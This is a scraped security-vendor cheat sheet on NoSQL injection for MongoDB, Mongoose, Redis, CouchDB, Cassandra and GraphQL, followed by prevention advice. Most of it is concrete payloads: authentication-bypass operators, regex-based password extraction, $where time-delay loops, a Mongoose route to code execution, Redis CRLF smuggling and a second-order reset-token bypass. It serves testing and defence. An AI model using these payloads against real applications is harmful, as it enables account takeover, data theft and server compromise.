---
title: "NoSQL injection cheat sheet (MongoDB, Redis, CouchDB, Cassandra, Mongoose, GraphQL)"
author: Zbigniew Banach (Invicti)
url: https://www.invicti.com/blog/web-security/nosql-injection-cheat-sheet
date_published: 2026-07-10
date_scraped: 2026-11-28
platform: other
disclosed_report: none
bounty: not stated
vuln_class: nosqli
---

<!-- Raw scraped text below (trimmed). Candidate #08. The multi-engine payload reference + CVE history. -->

# Invicti NoSQL injection cheat sheet

Most NoSQLi techniques are DATABASE-SPECIFIC (unlike SQLi). Attack surface depends on the target DB. Classification: CWE-943; OWASP A03:2021 / A05:2025. No single CVSS (depends on operator/code path reachable); Mongoose CVEs as reference: CVE-2024-53900 (9.1), CVE-2025-23061 (9.0).

## Detection tests
Syntax-breaking (watch for errors/changed behavior): `' " \ { } [ ] ; $`
Operator-injection: URL `param[$ne]=xyz` / `param[$gt]=` / `param[$regex]=.*`; JSON `{"param":{"$ne":null}}` / `{"$gt":""}` / `{"$regex":".*"}`. Behavior change vs a normal string = input forwarded to a query without type checking.
Four DAST engines model it: error-based (Mongo error signatures), boolean-based, time-based blind, operator injection.

## MongoDB
**Auth bypass:** `$ne` (`{"username":{"$ne":null},"password":{"$ne":null}}` = NoSQL `' OR 1=1--`); `$gt:""` (matches any non-empty); `$in:["admin","administrator","root"]` (try privileged usernames in one request). **Recon:** `$exists` (field present?), `$nin:["admin","guest"]` (next match / discover accounts).
**$regex extraction:** `{"username":"admin","password":{"$regex":"^a"}}` char-by-char; length `{"password":{"$regex":"^.{8}$"}}`.
**$where JS:** `{"$where":"1==1"}`, exfil `{"$where":"this.password[0]=='a'"}`. NOTE: server-side JS (`$where`/`$function`/`$accumulator`) DEPRECATED since MongoDB 8.0; `security.javascriptEnabled` can disable it; `$expr` does NOT run JS (not vulnerable). Treat `$where` as a LEGACY avenue to test, not assume.
**Time-based (JS enabled):** CPU wait-loop is more portable than `sleep()` (no `sleep` helper by default): `{"$where":"var d=new Date();do{var c=new Date();}while(c-d<5000);return true;"}`. OOB via `$where` is legacy (no `XMLHttpRequest` in the modern JS sandbox).
**Null-byte:** `category=fizzy%00` may truncate before the query (driver-dependent).
**PHP/Express bracket parsing:** `username[$ne]=value` -> `array('username'=>array('$ne'=>'value'))` (PHP, and Express `qs`). `GET /api/users?username[$ne]=invalid&password[$ne]=invalid`.
**HTTP header injection:** `X-User: {"$ne": null}` if a custom header reaches a query.

## Mongoose ODM (Node) - CVE-2024-53900 / CVE-2025-23061
`populate({match})` applies `match` filters in-process via the `sift` library (NO sandbox). Forwarding `req.query` into `populate({path,match:req.query.author})` lets a `$where` value MongoDB would reject reach `sift` and execute as JS on the NODE process = **RCE against the app server**, not just DB injection. CVE-2024-53900 (<8.8.3/7.8.3/6.13.5); CVE-2025-23061 bypass: `$where` nested under `$or` (`{"$or":[{"$where":"<expr>"}]}`) slipped the top-level check (<8.9.5). Fix: update + build the match object field-by-field from an allowlist; never forward `req.body`/`req.query`.

## Redis
RESP = plain newline-delimited text. Injection = app concatenating user input into a raw command -> CRLF `key\r\nSET injected_key "x"\r\n`. Rarely a direct web param; the real path is **SSRF into an internal Redis via Gopher** smuggling a raw RESP payload. `EVAL "return redis.call('GET',KEYS[1])" 1 secret_key` (Lua) = config failure (EVAL shouldn't be reachable).

## CouchDB
Two surfaces: Mango (JSON, mirrors MongoDB operators) + JS map/reduce views. **Mango auth bypass:** `{"selector":{"username":{"$ne":"nobody"},"password":{"$ne":"invalid"}}}`; `$regex` extraction same as Mongo. **CVE-2017-12635** (parser discrepancy, not operator injection): Erlang vs JS JSON parsers handled DUPLICATE `roles` keys differently - a `_users` doc with two `roles` keys validated against the first but stored the second -> non-admin grants self `_admin`. Chained with **CVE-2017-12636** (config change pointing CouchDB at an arbitrary executable) -> unauth write to RCE. (<1.7.0, 2.x<2.1.1.)

## Cassandra (CQL injection)
CQL has NO `UNION`, no subqueries, no `OR`, no `SLEEP()` (rules out union/time-based). What works: break out of a quoted string `' AND col2 = 'value`; abuse `ALLOW FILTERING` (`' ALLOW FILTERING --`) to force a scan past partition-key restrictions; recon via `SELECT keyspace_name,table_name FROM system_schema.tables` / `system_schema.columns`.

## GraphQL + MongoDB
Resolver forwarding a variable into a query without runtime type-checking: schema says `String!` but `{"username":{"$ne":null}}` slips through -> operator injection. Introspection (`__schema{types{fields{name args{...}}}}`) maps resolvers/args to test.

## Second-order
Payload stored then later used in a query unsanitized (password reset, profile updates). `{"email":"admin@example.com","token":{"$ne":null},"newPassword":"x"}` - the later query treats the field as trusted because it round-tripped once.

## Prevention
Never pass user objects into a query (validate scalar type per field - "an object where a string was expected is the entire attack class"); ODM strict mode (not a replacement); disable server-side JS (`javascriptEnabled:false`), prefer `$expr`; least privilege DB accounts; never forward request objects into `populate()`/`match`/`filter` (allowlist field-by-field); keep ODMs/drivers current (patched bugs get bypasses).
